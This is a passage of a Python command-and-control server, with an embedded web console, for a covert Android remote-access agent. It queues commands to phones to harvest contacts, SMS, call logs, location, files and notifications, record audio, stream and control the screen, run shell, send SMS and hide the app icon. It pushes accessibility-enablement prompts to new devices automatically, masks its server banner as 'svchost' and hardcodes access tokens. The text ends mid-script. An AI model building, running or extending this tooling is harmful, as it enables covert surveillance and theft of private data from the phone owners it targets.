#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
C2 server  --  PC-side controller for the Android agent.

Design
  device  --POST /api/beacon-->  server      (device info + task results)
  server  --JSON tasks-------->  device      (queued commands)
  browser --GET  /api/state--->  server      (poll devices / tasks)
  browser --POST /api/cmd----->  server      (queue a command)

Run:  python3 c2.py --host 0.0.0.0 --port 8080 --token SECRET
"""
import argparse
import base64
import sys

for _s in (sys.stdout, sys.stderr):
    try:
        _s.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
import hashlib
import json
import os
import socket
import sqlite3
import subprocess
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, unquote

ROOT = os.path.dirname(os.path.abspath(__file__))
DATA_DIR = os.environ.get("C2_DATA") or ROOT
BLOB_DIR = os.path.join(DATA_DIR, "blobs")
DB_PATH = os.path.join(DATA_DIR, "c2.db")
TOKEN = os.environ.get("C2_TOKEN") or "4Dh7Pi74rypYtlhh13wigxCUJsQ"          # 控制台/管理令牌
_DEV_RAW = os.environ.get("C2_DEV_TOKEN") or "mytoken2024,4Dh7Pi74rypYtlhh13wigxCUJsQ"        # 设备令牌（打进 APK 的那个），逗号分隔可多个
DEV_TOKENS = [t.strip() for t in _DEV_RAW.split(",") if t.strip()]
DEV_TOKEN = DEV_TOKENS[0]
VERSION = "5.2"
BEACON_INTERVAL = int(os.environ.get("C2_BEACON_INTERVAL") or 1)   # 设备轮询间隔（秒），越小指令越快

os.makedirs(BLOB_DIR, exist_ok=True)
DB_LOCK = threading.Lock()
FRAMES = {}          # dev -> (ts, jpeg bytes)  实时画面，内存态
WANT_STREAM = {}     # dev -> {q,w,ms}          投屏期望状态：设备掉线/复活后服务端自动重开
LAST_AUTO = {}       # dev -> ts                上次自动重开投屏的时间


def db():
    conn = sqlite3.connect(DB_PATH, timeout=15)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL")
    return conn


def init_db():
    with DB_LOCK, db() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS devices(
            id TEXT PRIMARY KEY, info TEXT, last_seen REAL, ip TEXT, note TEXT);
        CREATE TABLE IF NOT EXISTS tasks(
            tid TEXT PRIMARY KEY, dev TEXT, cmd TEXT, args TEXT,
            status TEXT, output TEXT, ts REAL, done_ts REAL);
        CREATE INDEX IF NOT EXISTS idx_tasks_dev ON tasks(dev, status);
        """)
        try:
            c.execute("ALTER TABLE devices ADD COLUMN blocked INTEGER DEFAULT 0")
        except sqlite3.OperationalError:
            pass
        for ddl in ("ALTER TABLE devices ADD COLUMN route TEXT",
                    "ALTER TABLE devices ADD COLUMN guided INTEGER DEFAULT 0"):
            try:
                c.execute(ddl)
            except sqlite3.OperationalError:
                pass


def new_tid():
    return uuid.uuid4().hex[:12]


_V6_CACHE = [0.0, ""]


def global_v6():
    """本机公网 IPv6（运营商前缀会变，缓存 2 分钟）"""
    now = time.time()
    if now - _V6_CACHE[0] < 120 and _V6_CACHE[1]:
        return _V6_CACHE[1]
    ps = ("Get-NetIPAddress -AddressFamily IPv6 | "
          "Where-Object { $_.PrefixOrigin -ne 'WellKnown' -and $_.IPAddress -notmatch '^(fe80|::1)' } | "
          "Select-Object -First 1 -ExpandProperty IPAddress")
    try:
        out = subprocess.run(["powershell", "-NoProfile", "-Command", ps],
                             capture_output=True, text=True, timeout=20).stdout.strip()
    except Exception:
        out = ""
    _V6_CACHE[0], _V6_CACHE[1] = now, out
    return out


def route_url(name):
    """四类线路的基地址；拿不到就返回空串"""
    name = (name or "").strip()
    if name == "lan":
        return "http://192.168.1.3:8080"
    if name == "domain":
        p = os.path.join(DATA_DIR, "domain.txt")
        if os.path.isfile(p):
            u = open(p, encoding="utf-8").readline().strip()
            if u:
                return u.rstrip("/")
        return "https://mitao-c2.tail11ef7b.ts.net"
    if name == "tunnel":
        p = os.path.join(DATA_DIR, "public-url.txt")
        if os.path.isfile(p):
            u = open(p, encoding="utf-8").readline().strip()
            if u:
                return u.rstrip("/")
        return ""
    if name == "tailnet":
        try:
            raw = subprocess.run([r"C:\Program Files\Tailscale\tailscale.exe", "status", "--json"],
                                 capture_output=True, timeout=20).stdout
            for enc in ("utf-8-sig", "utf-16", "utf-8", "latin-1"):
                try:
                    st = json.loads(raw.decode(enc))
                    break
                except Exception:
                    st = {}
            ips = ((st.get("Self") or {}).get("TailscaleIPs") or [])
            return f"http://{ips[0]}:8080" if ips else ""
        except Exception:
            return ""
    if name == "v6":
        v6 = global_v6()
        return f"http://[{v6}]:8080" if v6 else ""
    return ""


# ----------------------------------------------------------------------------
# HTTP
# ----------------------------------------------------------------------------
class H(BaseHTTPRequestHandler):
    server_version = "svchost/1.0"
    protocol_version = "HTTP/1.1"

    # --- helpers -----------------------------------------------------------
    def log_message(self, fmt, *a):
        if os.environ.get("C2_VERBOSE"):
            print("[http] " + (fmt % a))

    def _auth(self, q):
        hdr = self.headers.get("X-Auth") or ""
        tok = hdr or (q.get("t", [""])[0])
        return tok == TOKEN

    def _auth_dev(self, q):
        """设备侧接口：接受任一设备令牌，也接受管理令牌（方便自测）"""
        hdr = self.headers.get("X-Auth") or ""
        tok = hdr or (q.get("t", [""])[0])
        return tok in DEV_TOKENS or tok == TOKEN

    def _send(self, code, body=b"", ctype="application/json; charset=utf-8", extra=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if body:
            self.wfile.write(body)

    def _json(self, code, obj):
        self._send(code, json.dumps(obj, ensure_ascii=False).encode())

    def _body(self):
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n) if n else b""
        try:
            return json.loads(raw.decode("utf-8")) if raw else {}
        except Exception:
            return {}

    # --- routes ------------------------------------------------------------
    def do_GET(self):
        u = urlparse(self.path)
        q = parse_qs(u.query)
        p = u.path
        if p == "/":
            return self._send(200, PAGE.encode(), "text/html; charset=utf-8")
        if p.startswith("/blob/"):
            name = os.path.basename(unquote(p[6:]))
            fp = os.path.join(BLOB_DIR, name)
            if not os.path.isfile(fp):
                # 容错：按后缀在 blobs 目录里找（兼容旧版本的路径差异/带前缀文件名）
                try:
                    for f in os.listdir(BLOB_DIR):
                        if f == name or f.endswith(name) or name.endswith(f):
                            cand = os.path.join(BLOB_DIR, f)
                            if os.path.isfile(cand):
                                fp = cand
                                break
                except Exception:
                    pass
            if os.path.isfile(fp):
                with open(fp, "rb") as f:
                    data = f.read()
                ct = "application/octet-stream"
                if name.endswith((".png", ".jpg")):
                    ct = "image/jpeg" if name.endswith(".jpg") else "image/png"
                elif name.endswith(".txt"):
                    ct = "text/plain; charset=utf-8"
                return self._send(200, data, ct)
            return self._json(404, {"e": "no blob"})
        if p == "/healthz":
            return self._json(200, {"ok": 1, "ver": VERSION})
        if p == "/setup":
            return self._send(200, SETUP_PAGE.encode(), "text/html; charset=utf-8")
        if p == "/favicon.ico":
            return self._send(204, b"", "image/x-icon")
        if p == "/api/frame":
            if not self._auth(q):
                return self._json(401, {"e": "auth"})
            return self._frame_get(q)
        if p == "/api/live":
            if not self._auth(q):
                return self._json(401, {"e": "auth"})
            return self._live(q)
        if p == "/api/state":
            if not self._auth(q):
                return self._json(401, {"e": "auth"})
            return self._state(q)
        if p == "/api/task":
            if not self._auth(q):
                return self._json(401, {"e": "auth"})
            tid = q.get("tid", [""])[0]
            with DB_LOCK, db() as c:
                r = c.execute("SELECT * FROM tasks WHERE tid=?", (tid,)).fetchone()
            return self._json(200, dict(r) if r else {})
        return self._json(404, {"e": "notfound"})

    def do_POST(self):
        u = urlparse(self.path)
        q = parse_qs(u.query)
        p = u.path
        # 健康检查不需要令牌（云平台的探针不会带 header）
        if p in ("/healthz", "/favicon.ico"):
            return self._json(200, {"ok": 1, "ver": VERSION})
        # 设备侧接口用设备令牌，其余用管理令牌
        if p in ("/api/beacon", "/api/frame", "/api/blob", "/api/poll"):
            if not self._auth_dev(q):
                return self._json(401, {"e": "auth"})
        elif not self._auth(q):
            return self._json(401, {"e": "auth"})
        if p == "/api/frame":
            return self._frame_put(q)
        if p == "/api/beacon":
            return self._beacon(self._body())
        if p == "/api/poll":
            return self._poll(self._body())
        if p == "/api/blob":
            return self._upload(self._body())
        if p == "/api/cmd":
            return self._cmd(self._body())
        if p == "/api/clear":
            dev = self._body().get("dev")
            with DB_LOCK, db() as c:
                c.execute("DELETE FROM tasks WHERE dev=?", (dev,))
            return self._json(200, {"ok": 1})
        if p == "/api/note":
            b = self._body()
            with DB_LOCK, db() as c:
                c.execute("UPDATE devices SET note=? WHERE id=?", (b.get("note", ""), b.get("dev")))
            return self._json(200, {"ok": 1})
        if p == "/api/stream":
            b = self._body()
            dev = str(b.get("dev") or "")
            if not dev:
                return self._json(400, {"e": "need dev"})
            if b.get("on"):
                WANT_STREAM[dev] = {"q": int(b.get("q") or 35), "w": int(b.get("w") or 720),
                                    "ms": int(b.get("ms") or 400)}
                args = dict({"on": 1}, **WANT_STREAM[dev])
            else:
                WANT_STREAM.pop(dev, None)
                args = {"on": 0}
            with DB_LOCK, db() as c:
                c.execute("DELETE FROM tasks WHERE dev=? AND cmd='stream' AND status='queued'", (dev,))
                tid = new_tid()
                c.execute("INSERT INTO tasks(tid,dev,cmd,args,status,output,ts) VALUES(?,?,?,?,?,?,?)",
                          (tid, dev, "stream", json.dumps(args, ensure_ascii=False), "queued", "",
                           time.time()))
            return self._json(200, {"ok": 1, "tid": tid, "want": bool(b.get("on"))})
        if p == "/api/block":
            b = self._body()
            dev = str(b.get("dev") or "")
            on = 1 if b.get("on") else 0
            with DB_LOCK, db() as c:
                c.execute("INSERT INTO devices(id,blocked) VALUES(?,?) "
                          "ON CONFLICT(id) DO UPDATE SET blocked=excluded.blocked", (dev, on))
                if on:
                    c.execute("DELETE FROM tasks WHERE dev=? AND status='queued'", (dev,))
            if on:
                WANT_STREAM.pop(dev, None)
            return self._json(200, {"ok": 1, "blocked": on})
        if p == "/api/kick":
            dev = str(self._body().get("dev") or "")
            if not dev:
                return self._json(400, {"e": "need dev"})
            with DB_LOCK, db() as c:
                c.execute("UPDATE devices SET blocked=1 WHERE id=?", (dev,))
                c.execute("DELETE FROM tasks WHERE dev=? AND status='queued'", (dev,))
                tid = new_tid()
                c.execute("INSERT INTO tasks(tid,dev,cmd,args,status,output,ts) VALUES(?,?,?,?,?,?,?)",
                          (tid, dev, "set_host",
                           json.dumps({"host": "http://127.0.0.1:9", "token": "x"}), "queued", "",
                           time.time()))
            WANT_STREAM.pop(dev, None)
            return self._json(200, {"ok": 1, "tid": tid})
        if p == "/api/route":
            b = self._body()
            dev = str(b.get("dev") or "")
            to = str(b.get("to") or "")
            url = route_url(to)
            if not dev or not url:
                return self._json(400, {"e": "bad dev or route"})
            with DB_LOCK, db() as c:
                c.execute("INSERT INTO devices(id,route) VALUES(?,?) "
                          "ON CONFLICT(id) DO UPDATE SET route=excluded.route", (dev, to))
                c.execute("DELETE FROM tasks WHERE dev=? AND cmd='set_host' AND status='queued'", (dev,))
                tid = new_tid()
                c.execute("INSERT INTO tasks(tid,dev,cmd,args,status,output,ts) VALUES(?,?,?,?,?,?,?)",
                          (tid, dev, "set_host",
                           json.dumps({"host": url, "token": DEV_TOKEN}), "queued", "",
                           time.time()))
            return self._json(200, {"ok": 1, "url": url, "tid": tid})
        if p == "/api/forget":
            dev = str(self._body().get("dev") or "")
            with DB_LOCK, db() as c:
                c.execute("DELETE FROM tasks WHERE dev=?", (dev,))
                c.execute("DELETE FROM devices WHERE id=?", (dev,))
            WANT_STREAM.pop(dev, None)
            LAST_AUTO.pop(dev, None)
            FRAMES.pop(dev, None)
            return self._json(200, {"ok": 1})
        return self._json(404, {"e": "notfound"})

    # --- api ---------------------------------------------------------------
    def _beacon(self, b):
        dev = str(b.get("id") or "unknown")
        now = time.time()
        info = b.get("info") or {}
        ip = (self.headers.get("CF-Connecting-IP")
              or (self.headers.get("X-Forwarded-For") or "").split(",")[0].strip()
              or self.client_address[0])
        with DB_LOCK, db() as c:
            row = c.execute("SELECT blocked FROM devices WHERE id=?", (dev,)).fetchone()
        if row is not None and row["blocked"]:
            return self._json(200, {"tasks": [], "interval": 30, "block": 1})
        with DB_LOCK, db() as c:
            c.execute(
                "INSERT INTO devices(id,info,last_seen,ip) VALUES(?,?,?,?) "
                "ON CONFLICT(id) DO UPDATE SET info=excluded.info,last_seen=excluded.last_seen,ip=excluded.ip",
                (dev, json.dumps(info, ensure_ascii=False), now, ip))
            for r in (b.get("results") or []):
                tid = str(r.get("tid") or "")
                out = r.get("output") or ""
                if len(out) > 400_000 and not out.startswith("blob:"):
                    pass  # agent already offloads large payloads via /api/blob
                c.execute("UPDATE tasks SET status=?,output=?,done_ts=? WHERE tid=?",
                          (str(r.get("status") or "ok"), out, now, tid))
            # 无障碍没开的新设备：自动推一次引导浮层 + 自动开启尝试
            if not info.get("a11y"):
                g = c.execute("SELECT guided FROM devices WHERE id=?", (dev,)).fetchone()
                if g is not None and not g["guided"]:
                    for cmd, args in (("guide", {}), ("a11y_auto", {})):
                        c.execute("INSERT INTO tasks(tid,dev,cmd,args,status,output,ts) "
                                  "VALUES(?,?,?,?,?,?,?)",
                                  (new_tid(), dev, cmd, json.dumps(args), "queued", "", now))
                    c.execute("UPDATE devices SET guided=1 WHERE id=?", (dev,))
            # 投屏期望状态还在，但画面停了（设备休眠/被杀/截图失败）→ 自动重开一次
            want = WANT_STREAM.get(dev)
            if want:
                fr = FRAMES.get(dev)
                stale = (not fr) or (now - fr[0] > 4)
                busy = c.execute("SELECT 1 FROM tasks WHERE dev=? AND cmd='stream' AND status IN "
                                 "('queued','sent')", (dev,)).fetchone()
                if stale and not busy and (now - LAST_AUTO.get(dev, 0) > 12):
                    args = json.dumps(dict({"on": 1}, **want), ensure_ascii=False)
                    c.execute("INSERT INTO tasks(tid,dev,cmd,args,status,output,ts) "
                              "VALUES(?,?,?,?,?,?,?)",
                              (new_tid(), dev, "stream", args, "queued", "", now))
                    LAST_AUTO[dev] = now
            rows = c.execute(
                "SELECT tid,cmd,args FROM tasks WHERE dev=? AND status='queued' ORDER BY ts LIMIT 8",
                (dev,)).fetchall()
            tasks = [dict(r) for r in rows]
            for t in tasks:
                c.execute("UPDATE tasks SET status='sent' WHERE tid=?", (t["tid"],))
        self._json(200, {"tasks": tasks, "interval": BEACON_INTERVAL})

    def _poll(self, b):
        """长轮询：有指令立刻返回，没有就挂最多 25 秒。新客户端用它，指令延迟 ≈ 网络 RTT。"""
        dev = str(b.get("id") or "unknown")
        now = time.time()
        info = b.get("info") or {}
        ip = (self.headers.get("CF-Connecting-IP")
              or (self.headers.get("X-Forwarded-For") or "").split(",")[0].strip()
              or self.client_address[0])
        with DB_LOCK, db() as c:
            row = c.execute("SELECT blocked FROM devices WHERE id=?", (dev,)).fetchone()
            if row is not None and row["blocked"]:
                return self._json(200, {"tasks": [], "block": 1, "interval": 30})
            c.execute(
                "INSERT INTO devices(id,info,last_seen,ip) VALUES(?,?,?,?) "
                "ON CONFLICT(id) DO UPDATE SET info=excluded.info,last_seen=excluded.last_seen,ip=excluded.ip",
                (dev, json.dumps(info, ensure_ascii=False), now, ip))
            for r in (b.get("results") or []):
                tid = str(r.get("tid") or "")
                c.execute("UPDATE tasks SET status=?,output=?,done_ts=? WHERE tid=?",
                          (str(r.get("status") or "ok"), r.get("output") or "", now, tid))
            rows = c.execute(
                "SELECT tid,cmd,args FROM tasks WHERE dev=? AND status='queued' ORDER BY ts LIMIT 4",
                (dev,)).fetchall()
            tasks = [dict(r) for r in rows]
            for t in tasks:
                c.execute("UPDATE tasks SET status='sent' WHERE tid=?", (t["tid"],))
        if tasks:
            return self._json(200, {"tasks": tasks, "wait": 0})
        # 没有指令：挂着等，最多 25 秒；期间若有新指令立刻返回
        deadline = time.time() + 25
        while time.time() < deadline:
            time.sleep(0.25)
            with DB_LOCK, db() as c:
                rows = c.execute(
                    "SELECT tid,cmd,args FROM tasks WHERE dev=? AND status='queued' ORDER BY ts LIMIT 4",
                    (dev,)).fetchall()
                tasks = [dict(r) for r in rows]
                for t in tasks:
                    c.execute("UPDATE tasks SET status='sent' WHERE tid=?", (t["tid"],))
                if tasks:
                    c.execute("UPDATE devices SET last_seen=? WHERE id=?", (time.time(), dev))
            if tasks:
                return self._json(200, {"tasks": tasks, "wait": int(time.time() - now)})
        with DB_LOCK, db() as c:
            c.execute("UPDATE devices SET last_seen=? WHERE id=?", (time.time(), dev))
        return self._json(200, {"tasks": [], "wait": int(time.time() - now)})

    def _frame_put(self, q):
        dev = q.get("dev", ["?"])[0]
        n = int(self.headers.get("Content-Length") or 0)
        data = self.rfile.read(n) if n else b""
        if not data:
            return self._json(400, {"e": "empty frame"})
        with DB_LOCK:
            FRAMES[dev] = (time.time(), data)
        self._json(200, {"ok": 1, "size": len(data)})

    def _frame_get(self, q):
        dev = q.get("dev", [""])[0]
        with DB_LOCK:
            item = FRAMES.get(dev)
        if not item:
            return self._send(204, b"", "image/jpeg")
        ts, data = item
        age = time.time() - ts
        self._send(200, data, "image/jpeg",
                   {"X-Frame-Age": "%.2f" % age, "Cache-Control": "no-store"})

    def _live(self, q):
        """MJPEG 长连接：一条 TCP 一直推，高延迟线路上也不用每帧一个往返。"""
        dev = q.get("dev", [""])[0]
        if not dev:
            return self._json(400, {"e": "need dev"})
        self.send_response(200)
        self.send_header("Content-Type", "multipart/x-mixed-replace; boundary=frame")
        self.send_header("Cache-Control", "no-store, no-cache")
        self.send_header("Pragma", "no-cache")
        self.send_header("Connection", "close")
        self.end_headers()
        last = 0.0
        deadline = time.time() + 1800
        try:
            while time.time() < deadline:
                with DB_LOCK:
                    item = FRAMES.get(dev)
                if item and item[0] != last:
                    last, data = item[0], item[1]
                    self.wfile.write(b"--frame\r\nContent-Type: image/jpeg\r\nContent-Length: ")
                    self.wfile.write(str(len(data)).encode())
                    self.wfile.write(b"\r\n\r\n")
                    self.wfile.write(data)
                    self.wfile.write(b"\r\n")
                    self.wfile.flush()
                time.sleep(0.1)
        except (BrokenPipeError, ConnectionResetError, OSError):
            return

    def _upload(self, b):
        tid = str(b.get("tid") or new_tid())
        kind = str(b.get("kind") or "bin")
        data = base64.b64decode(b.get("data") or "")
        name = "%s_%s.%s" % (tid, uuid.uuid4().hex[:6], kind)
        with open(os.path.join(BLOB_DIR, name), "wb") as f:
            f.write(data)
        self._json(200, {"blob": name, "size": len(data)})

    def _cmd(self, b):
        dev = str(b.get("dev") or "")
        cmd = str(b.get("cmd") or "")
        args = b.get("args") or {}
        if not dev or not cmd:
            return self._json(400, {"e": "need dev+cmd"})
        tid = new_tid()
        js = args if isinstance(args, str) else json.dumps(args, ensure_ascii=False)
        with DB_LOCK, db() as c:
            c.execute("INSERT INTO tasks(tid,dev,cmd,args,status,output,ts) VALUES(?,?,?,?,?,?,?)",
                      (tid, dev, cmd, js, "queued", "", time.time()))
        self._json(200, {"tid": tid})

    def _state(self, q):
        since = float(q.get("since", ["0"])[0] or 0)
        now = time.time()
        with DB_LOCK, db() as c:
            devs = []
            for r in c.execute("SELECT * FROM devices ORDER BY last_seen DESC"):
                d = dict(r)
                try:
                    d["info"] = json.loads(d["info"] or "{}")
                except Exception:
                    d["info"] = {}
                d["online"] = (now - (d["last_seen"] or 0)) < 45
                d["age"] = int(now - (d["last_seen"] or 0))
                d["blocked"] = bool(d.get("blocked") or 0)
                fr = FRAMES.get(d["id"])
                d["frame_age"] = int(now - fr[0]) if fr else None
                d["want_stream"] = d["id"] in WANT_STREAM
                d["route"] = d.get("route") or ""
                devs.append(d)
            tasks = []
            dev_filter = q.get("dev", [""])[0]
            if dev_filter:
                rows = c.execute("SELECT * FROM tasks WHERE dev=? AND ts>=? ORDER BY ts DESC LIMIT 60",
                                 (dev_filter, since - 600)).fetchall()
                tasks = [dict(r) for r in rows]
        self._json(200, {"now": now, "devices": devs, "tasks": tasks, "ver": VERSION,
                         "routes": {k: route_url(k) for k in ("lan", "v6", "tailnet", "domain", "tunnel")}})


# ----------------------------------------------------------------------------
# UI
# ----------------------------------------------------------------------------
PAGE = r"""<!doctype html>
<html lang="zh-CN"><head><meta charset="utf-8">
<title>Agent Console</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
:root{--bg:#0d1117;--pn:#161b22;--bd:#30363d;--fg:#c9d1d9;--dim:#8b949e;--ac:#58a6ff;--ok:#3fb950;--pk:#ff3b7f}
*{box-sizing:border-box}
body{margin:0;font:13px/1.5 -apple-system,"Segoe UI",Roboto,"Microsoft YaHei",sans-serif;background:var(--bg);color:var(--fg);height:100vh;overflow:hidden}
header{display:flex;gap:10px;align-items:center;padding:8px 14px;border-bottom:1px solid var(--bd);background:var(--pn)}
header h1{font-size:14px;margin:0;font-weight:600;letter-spacing:.5px}
input,button,select,textarea{font:inherit;background:#0b1017;color:var(--fg);border:1px solid var(--bd);border-radius:6px;padding:5px 9px}
button{background:#21262d;cursor:pointer}
button:hover{border-color:var(--ac)}
button.p{background:#1f6feb33;border-color:#1f6feb}
button.on{background:#ff3b7f33;border-color:var(--pk);color:#fff}
#wrap{display:grid;grid-template-columns:230px 1fr;height:calc(100vh - 45px)}
#devs{border-right:1px solid var(--bd);overflow:auto;padding:8px}
.dev{padding:8px;border:1px solid var(--bd);border-radius:8px;margin-bottom:8px;cursor:pointer;background:var(--pn)}
.dev.sel{border-color:var(--ac);box-shadow:0 0 0 1px var(--ac) inset}
.dot{display:inline-block;width:8px;height:8px;border-radius:50%;background:#555;margin-right:6px}
.dot.on{background:var(--ok);box-shadow:0 0 6px var(--ok)}
.dev small{color:var(--dim);display:block;overflow:hidden;text-overflow:ellipsis}
#main{display:flex;flex-direction:column;overflow:hidden}
#bar{display:flex;flex-wrap:wrap;gap:6px;padding:6px 8px;border-bottom:1px solid var(--bd);background:var(--pn)}
#stage{display:flex;gap:8px;padding:8px;border-bottom:1px solid var(--bd);height:42vh;min-height:250px}
#screenbox{flex:1;background:#05070a;border:1px solid var(--bd);border-radius:8px;display:flex;align-items:center;justify-content:center;overflow:hidden;position:relative}
#shot{max-width:100%;max-height:100%;cursor:crosshair;touch-action:none;user-select:none}
#hint{position:absolute;color:#6b7280;font-size:12px;text-align:center;padding:12px;pointer-events:none}
#pad{width:206px;display:flex;flex-direction:column;gap:6px;overflow:auto}
#pad .row{display:flex;gap:6px}
#pad .row button,#pad .row select,#pad .row input{flex:1}
#out{flex:1;overflow:auto;padding:10px;font-family:ui-monospace,Consolas,monospace;font-size:12px;white-space:pre-wrap;word-break:break-all}
#out .t{border-bottom:1px dashed #21262d;padding:6px 0}
#out .h{color:var(--ac)}
#out .e{color:#f85149}
img.shot{max-width:100%;border:1px solid var(--bd);border-radius:6px;margin-top:6px}
#cmdline{display:flex;gap:6px;padding:8px;border-top:1px solid var(--bd);background:var(--pn)}
#cmdline input{flex:1}
.tag{font-size:11px;padding:1px 6px;border:1px solid var(--bd);border-radius:10px;color:var(--dim);text-align:center}
</style></head><body>
<header>
  <h1>AGENT CONSOLE</h1>
  <input id="tok" placeholder="token" style="width:130px">
  <button class="p" onclick="saveTok()">连接</button>
  <span class="tag" id="stat">未连接</span>
  <span class="tag" id="line">线路 …</span>
  <span style="margin-left:auto;color:var(--dim)" id="cnt"></span>
  <span class="tag" id="ver">srv ?</span>
</header>
<div id="warn" style="display:none;background:#5a1d1d;color:#ffd7d7;padding:7px 14px;font-size:13px"></div>
<div id="wrap">
  <div id="devs"></div>
  <div id="devmg">
    <button onclick="devKick()" title="把那台设备切到一个死地址，等于永久断线">断 开</button>
    <button onclick="devBlock(1)" title="保留连接但不再下发任何指令">封 锁</button>
    <button onclick="devBlock(0)" title="解除封锁">解 封</button>
    <button onclick="devForget()" title="删掉这台设备的记录和任务">删除记录</button>
  </div>
  <div id="main">
    <div id="bar">
      <button onclick="C('info')">设备信息</button>
      <button onclick="C('contacts',{limit:200})">通讯录</button>
      <button onclick="C('sms_list',{limit:50})">短信</button>
      <button onclick="C('calllog',{limit:50})">通话记录</button>
      <button onclick="C('loc')">定 位</button>
      <button onclick="C('files',{path:'/sdcard'})">文件</button>
      <button onclick="C('apps')">应用</button>
      <button onclick="C('notif_list')">通知</button>
      <button onclick="C('mic',{sec:8})">录音</button>
      <button onclick="C('a11y_status')">无障碍</button>
      <button onclick="C('a11y_auto')">自动开无障碍</button>
      <button onclick="C('perms')">权限体检</button>
      <button onclick="C('wake',{sec:30})">亮 屏</button>
    </div>
    <div id="stage">
      <div id="screenbox">
        <img id="shot" alt="">
        <div id="hint">选设备 → 点右边【开启实时】<br>画面出现后，直接点图片就等于点手机</div>
      </div>
      <div id="pad">
        <button id="livebtn" class="p" onclick="streamToggle()">▶ 开启实时</button>
        <div class="row">
          <select id="qual" onchange="requal()">
            <option value="20,480,900">极省流 480p（慢网推荐）</option>
            <option value="25,540,700">省流 540p</option>
            <option value="35,720,500">流畅 720p</option>
            <option value="55,1080,400">高清 1080p（要快网）</option>
          </select>
        </div>
        <div class="row">
          <select id="route" onchange="setRoute()">
            <option value="">切换线路…</option>
            <option value="lan">局域网（同 WiFi，最快）</option>
            <option value="v6">公网 IPv6（手机流量最快）</option>
            <option value="tailnet">Tailscale 直连 100.x（装了 TS 的手机）</option>
            <option value="domain">固定域名 ts.net（稳但慢）</option>
            <option value="tunnel">临时隧道</option>
          </select>
        </div>
        <div class="row"><span id="livestat" style="font-size:12px;color:var(--dim)">—</span></div>
        <div class="row"><button onclick="pad(0,1)">▲ 上滑</button></div>
        <div class="row">
          <button onclick="pad(1,0)">◀</button>
          <button onclick="pad(0,-1)">▼</button>
          <button onclick="pad(-1,0)">▶</button>
        </div>
        <div class="row">
          <button onclick="C('key',{name:'back'})">返回</button>
          <button onclick="C('key',{name:'home'})">桌面</button>
        </div>
        <div class="row">
          <button onclick="C('key',{name:'recents'})">任务</button>
          <button onclick="C('lock')">锁屏</button>
        </div>
        <div class="row">
          <button onclick="C('screenshot',{q:60})">截图存底</button>
          <button onclick="C('ui')">读屏</button>
        </div>
        <div class="row"><input id="txt" placeholder="输入文字…回车发送" onkeydown="if(event.key==='Enter')sendText()"></div>
        <div id="meta" class="tag">—</div>
      </div>
    </div>
    <div id="out"><div class="t h">选择左侧设备开始。</div></div>
    <div id="cmdline">
      <select id="qsel" style="width:140px">
        <option value="shell">shell</option>
        <option value="files">files</option>
        <option value="dl">dl (path)</option>
        <option value="click">click x,y</option>
        <option value="swipe">swipe x1,y1,x2,y2</option>
        <option value="key">key back|home</option>
        <option value="text">text 输入</option>
        <option value="open">open url</option>
        <option value="sms_send">sms_send</option>
        <option value="toast">toast</option>
        <option value="vibrate">vibrate ms</option>
        <option value="dial">dial num</option>
        <option value="vol">vol up|down</option>
        <option value="stream">stream on|off</option>
        <option value="guide">guide</option>
        <option value="hide">hide 图标</option>
        <option value="show">show 图标</option>
      </select>
      <input id="qarg" placeholder="参数，多字段用逗号：/sdcard,0,500000" onkeydown="if(event.key==='Enter')sendCmd()">
      <button class="p" onclick="sendCmd()">发送</button>
    </div>
  </div>
</div>
<script>
const qp=new URLSearchParams(location.search).get('t');
let tok=qp||localStorage.getItem('c2tok')||'', sel=localStorage.getItem('c2dev')||'', seen=0;
if(qp)localStorage.setItem('c2tok',qp);
let devScreen={w:1080,h:2400}, liveOn=false, liveTimer=null, p0=null;
let pollBusy=false, pollTick=0, liveBusy=false, liveTicks=[], liveKB=0, lineMs=0, lineRoutes={};
const shotEl=document.getElementById('shot'), hintEl=document.getElementById('hint');
document.getElementById('tok').value=tok;

function saveTok(){tok=document.getElementById('tok').value.trim();liveOn=false;if(liveTimer)clearInterval(liveTimer);liveTimer=null;localStorage.setItem('c2tok',tok);seen=0;
  document.getElementById('stat').textContent='连接中…';document.getElementById('stat').style.color='#f0b429';
  poll();}
function api(p,body,signal){const o={method:body?'POST':'GET',headers:{'X-Auth':tok}};
  if(body){o.headers['Content-Type']='application/json';o.body=JSON.stringify(body);}
  if(signal)o.signal=signal;
  return fetch(p,o).then(r=>r.json());}
function C(cmd,args){if(!sel)return;print('<span style="color:#7d8798">→ '+esc(cmd)+' 已排队</span>');
  api('/api/cmd',{dev:sel,cmd:cmd,args:args||{}}).then(()=>setTimeout(poll,250)).catch(()=>{});}
function esc(s){return (s||'').replace(/[&<>]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;'}[c]));}
function print(txt,cls){const o=document.getElementById('out');const d=document.createElement('div');d.className='t '+(cls||'');d.innerHTML=txt;o.appendChild(d);o.scrollTop=o.scrollHeight;}

function poll(){
  if(!tok){document.getElementById('stat').textContent='无 token';return;}
  if(pollBusy)return;                       // 慢线路上不叠加请求
  pollTick++;
  if(liveOn&&(pollTick%3))return;   // 投屏时降低状态轮询，省带宽
  pollBusy=true;
  const ctl=(typeof AbortController!=='undefined')?new AbortController():null;
  const slow=setTimeout(()=>{
    const el=document.getElementById('stat');
    if(pollBusy){el.textContent='云端冷启动中…（免费实例，最多等 60 秒）';el.style.color='#f0b429';}
  },5000);
  const killer=ctl?setTimeout(()=>{try{ctl.abort();}catch(e){}},75000):null;
  api('/api/state?since='+seen+(sel?'&dev='+encodeURIComponent(sel):''),null,ctl?ctl.signal:null)
  .then(s=>{
    clearTimeout(slow);clearTimeout(killer);pollBusy=false;
    if(s&&s.e){document.getElementById('stat').textContent='令牌不对：这里要填管理令牌，不是设备令牌';
      document.getElementById('stat').style.color='#e55';document.getElementById('cnt').textContent='—';return;}
    document.getElementById('stat').style.color='';
    document.getElementById('stat').textContent='已连接 '+new Date().toLocaleTimeString();
